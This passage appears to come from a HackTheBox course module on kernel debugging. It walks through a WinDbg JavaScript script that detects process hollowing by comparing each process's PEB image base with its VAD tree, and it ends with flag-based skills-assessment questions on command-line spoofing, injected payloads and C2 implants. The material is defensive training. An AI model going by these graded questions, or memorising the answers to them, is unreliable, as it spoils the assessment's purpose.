    <SNIP>
```

The PEB indicates that the process's image starts at the virtual address `00007ff760330000`. The Virtual Page Number (VPN) corresponding to this address is `0x7ff760330`:

```shell
2: kd> .process ffff9f0b862c50c0
Implicit process is now ffff9f0b`862c50c0
WARNING: .cache forcedecodeuser is not enabled
2: kd> !peb
PEB at 0000002345632000
    InheritedAddressSpace:    No
    ReadImageFileExecOptions: No
    BeingDebugged:            No
    ImageBaseAddress:         00007ff760330000

2: kd> dx ((0x00007ff760330000 >> 12) & 0x0000000FFFFFFFFF),x

<SNIP> : 0x7ff760330
```

Once again, the irregularity is apparent: `00007ff760330000` is not the starting address of `calc.exe` but rather corresponds to the `THD8E0.tmp` file observed in the VAD tree, which contains the image of `mimikatz.exe`.

---

## Defensive Script

We now aim to develop a script that operates in kernel debugging mode, designed to detect processes exhibiting discrepancies between the base address of their image as declared in their VAD tree and the value of the `ImageBaseAddress` member in their PEB. Below is a breakdown of the script's components, with the complete script available at the end of this section.

First, we'll define the utility functions required for the script. As their names imply, the `isKernelAddress` function checks whether a virtual address belongs to kernel space, `NullifyLastDigit` nullifies the last digit of an address, and `Get64BitsAddressVpn` extracts the Virtual Page Number (VPN) from a 64-bit address:

```js
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);
const execute = x => host.namespace.Debugger.Utility.Control.ExecuteCommand(x);

const isKernelAddress = x => {
    const addressValue = BigInt(`0x${x.toString(16)}`);
    const maskedValue = addressValue & BigInt("0xFFFF000000000000");
    return maskedValue === BigInt("0xFFFF000000000000");
};

const NullifyLastDigit = x => {
    const addressValue = BigInt(`0x${x.toString(16)}`);
    const maskedValue = addressValue & BigInt("0xFFFFFFFFFFFFFFF0");
    return maskedValue;
};

const Get64BitsAddressVpn = x => {
    const addressValue = BigInt(`0x${x.toString(16)}`);
    const shifted = addressValue >> BigInt(12);
    const maskedValue = shifted & BigInt("0x00000000FFFFFFFF");
    return maskedValue;
};
```

As previously mentioned, each VAD element is also of type `RTL_BALANCED_NODE`. Therefore, the `RecursiveVadCheck` function recursively traverses all nodes of a process's VAD tree. When it encounters the VAD entry that describes the region containing the process's image, it verifies whether the starting VPN of this region matches the VPN of the `ImageBaseAddress` obtained from the PEB. If the VPNs match, the process is considered normal; otherwise, we infer that the process may be hollowed:

```js
function RecursiveVadCheck(address, procName, imageBaseAddress) {

    const node = host.evaluateExpression(`(_RTL_BALANCED_NODE*)${address}`);

    try {

        if (address.toString(16) != 0x0) {

            const mmvadShort = host.evaluateExpression(`(_MMVAD_SHORT*)${address}`);

            const mmvad = host.evaluateExpression(`(_MMVAD*)${address}`);
            
            if (mmvad.Subsection.address.toString(16) != 0x0) {
                
                const controlArea = host.evaluateExpression(`(_CONTROL_AREA**)${mmvad.Subsection.address}`);

                if (isKernelAddress(controlArea.address)) {

                    const fileObjectPtr = NullifyLastDigit(controlArea.FilePointer.Object.address).toString(16);

                    if (fileObjectPtr != 0x0) {
                        
                        const fileObj = host.evaluateExpression(`(_FILE_OBJECT*)0x${fileObjectPtr}`);

                        if (fileObj.FileName.toString().endsWith(`${procName}\"`)) {

                            if(Get64BitsAddressVpn(imageBaseAddress).toString(16) != mmvadShort.StartingVpn.toString(16)) {
                                log(procName + " is hollowed !");
                            } 
                        }
                    }
                }
            }
            
            RecursiveVadCheck(node.Left.address, procName, imageBaseAddress);
            RecursiveVadCheck(node.Right.address, procName, imageBaseAddress);
        }

    } catch(e) {
        log(`${e.message}`);
    }

    return false;
}
```

The `CheckImageBaseAddressIntegrity` function retrieves the process name and the root of the VAD tree, then invokes `RecursiveVadCheck` with the required arguments:

```js
function CheckImageBaseAddressIntegrity(eprocess, imageBaseAddress) {

    let mmvad = host.evaluateExpression(`(_MMVAD*)${eprocess.VadRoot.Root.address}`);

    const imageFileName = eprocess.ImageFileName;

    let fileName = "";
    for (let i = 0; i < 15; i++) {
        const charCode = imageFileName[i];
        if (charCode === 0) break; 
        fileName += String.fromCharCode(charCode);
    }

    RecursiveVadCheck(mmvad.address, fileName, imageBaseAddress);
}
```

The ``GetProcessImageBaseAddress`` function retrieves the value of the ``ImageBaseAddress`` member from the PEB:

```js
function GetProcessImageBaseAddress(eprocess) {
    
    const pebAddress = eprocess.Peb.address;
    
    if(pebAddress != 0x0) {
        const peb = host.evaluateExpression(`*(_PEB*)0x${pebAddress.toString(16)}`);
        return peb.ImageBaseAddress?.address || 0x0;
    }

    return 0x0;
}
```

A list of running processes can be accessed through `Debugger.Sessions[0x0].Processes`, where `Sessions[0x0]` represents our current kernel debugging session:

```shell
2: kd> dx -r1 @$debuggerRootNamespace.Debugger.Sessions[0x0].Processes

    [0x0]            : Idle [Switch To]
    [0x4]            : System [Switch To]
    [0x84]           : Secure System [Switch To]
    [0xa4]           : Registry [Switch To]
    [0x2c4]          : smss.exe [Switch To]
    <SNIP>
```

The `inspectAllProcessesForHollow` function accesses the same object to iterate over all processes and perform the hollowing check on each one:

```js
function inspectAllProcessesForHollow() {
    
    const processes = host.namespace.Debugger.Sessions.First().Processes;

    for (const process of processes) {
        
        process.SwitchTo();

        const eprocess = process.KernelObject;
        const imageBaseAddr = GetProcessImageBaseAddress(eprocess);

        if(imageBaseAddr != 0x0) {
            CheckImageBaseAddressIntegrity(eprocess, imageBaseAddr);
        }
    }
}
```

Finally, the `invokeScript` function calls `inspectAllProcessesForHollow()` when the script is executed:

```js
function invokeScript() {

    inspectAllProcessesForHollow();
}
```

Thus, when we execute the script using `.scriptrun` and allow it sufficient time to scan all processes, it successfully identifies the names of the two processes that were hollowed earlier in this section:

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Note: The <code>find-hollow.js</code> must be transfered to the target from the workstation.</p>
    </div>
</div>

```shell
2: kd> .scriptrun C:\WinDbg\Scripts\find-hollow.js

JavaScript script successfully loaded from 'C:\WinDbg\Scripts\find-hollow.js'

<SNIP>

notepad.exe is hollowed !
calc.exe is hollowed !
```

The complete script can be found below. We suggest taking time to go over it to understand the logic and functions implemented in detail.

```js
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);
const execute = x => host.namespace.Debugger.Utility.Control.ExecuteCommand(x);

const isKernelAddress = x => {
    const addressValue = BigInt(`0x${x.toString(16)}`);
    const maskedValue = addressValue & BigInt("0xFFFF000000000000");
    return maskedValue === BigInt("0xFFFF000000000000");
};

const NullifyLastDigit = x => {
    const addressValue = BigInt(`0x${x.toString(16)}`);
    const maskedValue = addressValue & BigInt("0xFFFFFFFFFFFFFFF0");
    return maskedValue;
};

const Get64BitsAddressVpn = x => {
    const addressValue = BigInt(`0x${x.toString(16)}`);
    const shifted = addressValue >> BigInt(12);
    const maskedValue = shifted & BigInt("0x00000000FFFFFFFF");
    return maskedValue;
};


function RecursiveVadCheck(address, procName, imageBaseAddress) {

    const node = host.evaluateExpression(`(_RTL_BALANCED_NODE*)${address}`);

    try {

        if (address.toString(16) != 0x0) {

            const mmvadShort = host.evaluateExpression(`(_MMVAD_SHORT*)${address}`);

            const mmvad = host.evaluateExpression(`(_MMVAD*)${address}`);
            
            if (mmvad.Subsection.address.toString(16) != 0x0) {
                
                const controlArea = host.evaluateExpression(`(_CONTROL_AREA**)${mmvad.Subsection.address}`);

                if (isKernelAddress(controlArea.address)) {

                    const fileObjectPtr = NullifyLastDigit(controlArea.FilePointer.Object.address).toString(16);

                    if (fileObjectPtr != 0x0) {
                        
                        const fileObj = host.evaluateExpression(`(_FILE_OBJECT*)0x${fileObjectPtr}`);

                        if (fileObj.FileName.toString().endsWith(`${procName}\"`)) {

                            if(Get64BitsAddressVpn(imageBaseAddress).toString(16) != mmvadShort.StartingVpn.toString(16)) {
                                log(procName + " is hollowed !");
                            } 
                        }
                    }
                }
            }
            
            RecursiveVadCheck(node.Left.address, procName, imageBaseAddress);
            RecursiveVadCheck(node.Right.address, procName, imageBaseAddress);
        }

    } catch(e) {
        log(`${e.message}`);
    }

    return false;
}

function CheckImageBaseAddressIntegrity(eprocess, imageBaseAddress) {

    let mmvad = host.evaluateExpression(`(_MMVAD*)${eprocess.VadRoot.Root.address}`);

    const imageFileName = eprocess.ImageFileName;

    let fileName = "";
    for (let i = 0; i < 15; i++) {
        const charCode = imageFileName[i];
        if (charCode === 0) break; 
        fileName += String.fromCharCode(charCode);
    }

    RecursiveVadCheck(mmvad.address, fileName, imageBaseAddress);

}

function GetProcessImageBaseAddress(eprocess) {
    
    const pebAddress = eprocess.Peb.address;
    
    if(pebAddress != 0x0) {
        const peb = host.evaluateExpression(`*(_PEB*)0x${pebAddress.toString(16)}`);
        return peb.ImageBaseAddress?.address || 0x0;
    }

    return 0x0;
}


function inspectAllProcessesForHollow() {
    
    const processes = host.namespace.Debugger.Sessions.First().Processes;

    for (const process of processes) {
        
        process.SwitchTo();

        const eprocess = process.KernelObject;
        const imageBaseAddr = GetProcessImageBaseAddress(eprocess);

        if(imageBaseAddr != 0x0) {
            CheckImageBaseAddressIntegrity(eprocess, imageBaseAddr);
        }
    }
}

function invokeScript() {

    inspectAllProcessesForHollow();
}
```


# Skills Assessment

There's a flag to find for each question. The flags format is `HTB{***}`.

## _1. The Hidden Command Line_ 

The `LegitProgram.exe` process seems to spoof its command line in order to bypass security systems and analysts. Can you find out the command line this program uses to overwrite and spoof the legitimate command line? (The flag is the spoofed command line)

<br>

## _2. PExpress_

A program has been spotted performing unusual operations in the Windows Registry, including ``setting`` some registry keys. In addition to that, it appears the program is retrieving an encrypted payload from a remote server, which is responsible for the registry modifications.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The zipped trace file for this Question is available below. If you're using <code>PwnBox</code>, you can download it using either <code>wget</code> or a web browser. After that, you'll need to transfer it to the Windows 10 target system using <code>scp</code> or a shared folder with <code>xfreerdp</code>.</p>
    </div>
</div>

- 2.1. Can you first find out which registry key value the program is `trying to set`?

- 2.2. Can you then find where the injected payload is located? (The flag is located at ``<payload_address>+0x330``)

<br>

## _3. C²_

A program was spotted performing strange actions on one of the employee's computers. Abnormal network traffic to a remote server was also reported, originating from this executable as if it were executing commands that it continually received. Can you craft a simple JavaScript script to retrieve all the commands received and then executed by the implant? The flag is one of the received commands.


